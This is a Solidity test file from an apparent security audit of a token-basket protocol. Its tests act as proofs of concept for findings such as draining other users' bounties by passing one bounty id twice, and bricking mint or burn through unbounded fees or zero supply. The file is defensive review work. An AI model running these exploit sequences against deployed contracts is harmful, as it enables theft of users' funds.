pragma solidity =0.8.7;

// Reviewer A (value flows). Written for solc 0.8.7 (the pinned project compiler), so it does not import forge-std
// (forge-std Test.sol needs >=0.8.13). It talks to the cheatcode address directly.

import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { Factory } from "../../contracts/Factory.sol";
import { Basket } from "../../contracts/Basket.sol";
import { Auction } from "../../contracts/Auction.sol";
import { TestToken } from "../../contracts/test/TestToken.sol";
import { IAuction } from "../../contracts/interfaces/IAuction.sol";
import { IBasket } from "../../contracts/interfaces/IBasket.sol";
import { IFactory } from "../../contracts/interfaces/IFactory.sol";

interface Vm {
    function roll(uint256) external;
    function warp(uint256) external;
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function expectRevert() external;
}

contract ReviewATest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant BASE = 1e18;
    uint256 constant TIMELOCK = 4 * 60 * 24; // blocks
    uint256 constant ONE_DAY = 4 * 60 * 24;  // blocks

    Factory factory;
    Basket basket;
    Auction auction;
    TestToken tA;
    TestToken tB;
    TestToken bountyTok;

    address publisher = address(0xB0B);
    address creator = address(0xC0FFEE);
    address attacker = address(0xA77AC);
    address alice = address(0xA11CE);
    address bob = address(0xB0B0B0);

    uint256 constant WA = 5e18;
    uint256 constant WB = 1e18;

    function _eq(uint256 a, uint256 b, string memory m) internal pure { require(a == b, m); }

    function setUp() public {
        vm.warp(1_000_000);
        vm.roll(100);
        Auction aImpl = new Auction();
        Basket bImpl = new Basket();
        factory = new Factory(IAuction(address(aImpl)), IBasket(address(bImpl)));
        tA = new TestToken("A", "A");
        tB = new TestToken("B", "B");
        bountyTok = new TestToken("BT", "BT");

        address[] memory toks = new address[](2);
        toks[0] = address(tA); toks[1] = address(tB);
        uint256[] memory ws = new uint256[](2);
        ws[0] = WA; ws[1] = WB;

        vm.prank(publisher);
        uint256 id = factory.proposeBasketLicense(1e15, "IDX", "IDX", toks, ws);

        vm.startPrank(creator);
        tA.mint(WA); tB.mint(WB);
        tA.approve(address(factory), WA); tB.approve(address(factory), WB);
        basket = Basket(address(factory.createBasket(id)));
        vm.stopPrank();
        auction = Auction(address(basket.auction()));
    }

    function _startAuctionSameWeights() internal {
        address[] memory toks = new address[](2);
        toks[0] = address(tA); toks[1] = address(tB);
        uint256[] memory ws = new uint256[](2);
        ws[0] = WA; ws[1] = WB;
        vm.prank(publisher);
        basket.publishNewIndex(toks, ws);
        vm.roll(block.number + TIMELOCK);
        vm.prank(publisher);
        basket.publishNewIndex(new address[](0), new uint256[](0));
        require(auction.auctionOngoing(), "auction not started");
    }

    /// A-01: withdrawBounty clears `active` on a memory copy, so one bounty id can be paid many times.
    /// Any bonder drains every bounty token held by the Auction (other depositors' bounties included).
    function test_A01_bountyClaimedTwice_drainsOthers() public {
        // two independent bounty depositors, 100 each
        vm.startPrank(alice); bountyTok.mint(100e18); bountyTok.approve(address(auction), 100e18);
        uint256 idAlice = auction.addBounty(IERC20(address(bountyTok)), 100e18); vm.stopPrank();
        vm.startPrank(bob); bountyTok.mint(100e18); bountyTok.approve(address(auction), 100e18);
        auction.addBounty(IERC20(address(bountyTok)), 100e18); vm.stopPrank();

        // attacker buys a bond-sized slice of the basket (ordinary holder)
        vm.prank(creator); basket.transfer(attacker, 1e16);

        _startAuctionSameWeights();
        vm.roll(block.number + 10000); // newRatio = 2*ibRatio - 1e18 = 1e18: current balances already suffice
        vm.startPrank(attacker);
        basket.approve(address(auction), type(uint256).max);
        auction.bondForRebalance();
        uint256[] memory ids = new uint256[](2);
        ids[0] = idAlice; ids[1] = idAlice; // the same id twice
        auction.settleAuction(ids, new address[](0), new uint256[](0), new address[](0), new uint256[](0));
        vm.stopPrank();

        _eq(bountyTok.balanceOf(attacker), 200e18, "attacker got both bounties via one id");
        _eq(bountyTok.balanceOf(address(auction)), 0, "bob's bounty is gone");
    }

    /// A-01 (second face): after a settle the claimed bounty is still active and can be claimed again in a later auction.
    function test_A01_bountyStillActiveAfterClaim() public {
        vm.startPrank(alice); bountyTok.mint(100e18); bountyTok.approve(address(auction), 100e18);
        uint256 idAlice = auction.addBounty(IERC20(address(bountyTok)), 100e18); vm.stopPrank();
        vm.startPrank(bob); bountyTok.mint(100e18); bountyTok.approve(address(auction), 100e18);
        auction.addBounty(IERC20(address(bountyTok)), 100e18); vm.stopPrank();
        vm.prank(creator); basket.transfer(attacker, 1e16);

        uint256[] memory ids = new uint256[](1);
        ids[0] = idAlice;
        for (uint256 round = 0; round < 2; round++) {
            _startAuctionSameWeights();
            vm.roll(block.number + 10000);
            vm.startPrank(attacker);
            basket.approve(address(auction), type(uint256).max);
            auction.bondForRebalance();
            auction.settleAuction(ids, new address[](0), new uint256[](0), new address[](0), new uint256[](0));
            vm.stopPrank();
        }
        _eq(bountyTok.balanceOf(attacker), 200e18, "same bounty id paid in two auctions");
    }

    /// A-02: once totalSupply reaches 0 (every holder burned), handleFees divides by totalSupply() == 0 and every
    /// later mint reverts: the basket can never be used again and leftover underlying is stuck.
    function test_A02_mintBrickedAfterSupplyHitsZero() public {
        vm.startPrank(creator);
        basket.burn(basket.balanceOf(creator));
        vm.stopPrank();
        _eq(basket.totalSupply(), 0, "supply zero");

        vm.startPrank(alice);
        tA.mint(WA); tB.mint(WB);
        tA.approve(address(basket), WA); tB.approve(address(basket), WB);
        vm.expectRevert();
        basket.mint(1e18);
        vm.stopPrank();
    }

    /// A-03: bondBurn burns the bonder's basket tokens without raising ibRatio, so the underlying that backed the bond
    /// belongs to nobody: after every remaining holder burns, it stays in the Basket forever (and A-02 blocks re-use).
    function test_A03_bondBurnLeavesUnderlyingOrphaned() public {
        vm.prank(creator); basket.transfer(attacker, 1e16);
        _startAuctionSameWeights();
        vm.startPrank(attacker);
        basket.approve(address(auction), type(uint256).max);
        auction.bondForRebalance();
        vm.stopPrank();
        uint256 bond = auction.bondAmount();
        require(bond > 0, "bond");

        vm.roll(block.number + ONE_DAY);
        vm.prank(alice); // anyone
        auction.bondBurn();
        _eq(basket.ibRatio(), BASE, "ibRatio unchanged by the burn");

        // every remaining holder exits (same timestamp: no fee accrual)
        vm.startPrank(creator); basket.burn(basket.balanceOf(creator)); vm.stopPrank();
        vm.startPrank(attacker); basket.burn(basket.balanceOf(attacker)); vm.stopPrank();
        _eq(basket.totalSupply(), 0, "no holders left");

        // underlying backing the burned bond is orphaned
        _eq(tA.balanceOf(address(basket)), bond * WA / BASE, "orphaned A");
        _eq(tB.balanceOf(address(basket)), bond * WB / BASE, "orphaned B");
        require(tA.balanceOf(address(basket)) > 0, "nonzero orphan");
    }

    /// A-04: licenseFee has no upper bound. Once timeDiff * licenseFee / ONE_YEAR >= 1e18, handleFees underflows
    /// (BASE - feePct) or divides by zero, and burn reverts forever (feePct only grows), locking all underlying.
    function test_A04_unboundedLicenseFee_locksBurn() public {
        uint256 huge = 1e30;
        vm.prank(publisher); basket.changeLicenseFee(huge);
        vm.roll(block.number + TIMELOCK);
        vm.prank(publisher); basket.changeLicenseFee(huge);
        _eq(basket.licenseFee(), huge, "fee set");

        vm.warp(block.timestamp + 1 days);
        uint256 bal = basket.balanceOf(creator);
        vm.startPrank(creator);
        vm.expectRevert();
        basket.burn(bal);
        vm.stopPrank();

        // and it never recovers: later still reverts
        vm.warp(block.timestamp + 365 days);
        vm.startPrank(creator);
        vm.expectRevert();
        basket.burn(bal);
        vm.stopPrank();
    }

    /// A-04 (no malice needed): a 100%/year fee (accepted by proposeBasketLicense) bricks burn after one year idle.
    function test_A04_highButLegalFee_bricksAfterIdleYear() public {
        vm.prank(publisher); basket.changeLicenseFee(1e18);
        vm.roll(block.number + TIMELOCK);
        vm.prank(publisher); basket.changeLicenseFee(1e18);
        vm.warp(block.timestamp + 365.25 days + 1);
        uint256 bal = basket.balanceOf(creator);
        vm.startPrank(creator);
        vm.expectRevert();
        basket.burn(bal);
        vm.stopPrank();
    }

    // ---------------- seen / sound checks (not claims) ----------------

    /// sound: a clone Basket cannot be re-initialized (OZ 4.3.2 __ERC20_init carries `initializer`).
    function test_sound_basketReinitReverts() public {
        address[] memory toks = new address[](1); toks[0] = address(tA);
        uint256[] memory ws = new uint256[](1); ws[0] = 1;
        IFactory.Proposal memory p = IFactory.Proposal(0, "x", "x", attacker, toks, ws, address(0));
        vm.prank(attacker);
        vm.expectRevert();
        basket.initialize(p, IAuction(attacker));
    }

    /// seen: mint of a small amount pulls 0 of a low-weight token (rounding in the minter's favour; dust only).
    function test_seen_mintRoundsDownToZero() public {
        // let fees accrue so ibRatio < 1e18, then mint 1 share-wei: B pull = 1*1e18*ibRatio/1e36 = 0
        vm.warp(block.timestamp + 30 days);
        vm.startPrank(creator); basket.burn(1); vm.stopPrank(); // checkpoints fees, ibRatio drops
        require(basket.ibRatio() < BASE, "ibRatio dropped");
        vm.startPrank(alice);
        tA.mint(10); tA.approve(address(basket), 10); // alice holds no B at all
        basket.mint(1);
        vm.stopPrank();
        _eq(basket.balanceOf(alice), 1, "share minted");
        _eq(tB.balanceOf(alice), 0, "paid no B");
    }

    /// seen: bondAmount = totalSupply / 400 is 0 when supply < 400 wei; bonding is free.
    function test_seen_zeroBondWhenTinySupply() public {
        // shrink supply to 399 wei
        vm.startPrank(creator); basket.burn(basket.balanceOf(creator) - 399); vm.stopPrank();
        _startAuctionSameWeights();
        vm.prank(attacker);
        auction.bondForRebalance();
        _eq(auction.bondAmount(), 0, "free bond");
        require(auction.auctionBonder() == attacker, "attacker bonded with nothing");
    }

    /// seen: if the Factory owner renounces, owner() == 0 and _mint(address(0), ...) in handleFees bricks mint/burn.
    function test_seen_ownerRenounceBricksBaskets() public {
        factory.renounceOwnership();
        vm.warp(block.timestamp + 1);
        uint256 bal = basket.balanceOf(creator);
        vm.startPrank(creator);
        vm.expectRevert();
        basket.burn(bal);
        vm.stopPrank();
    }
}
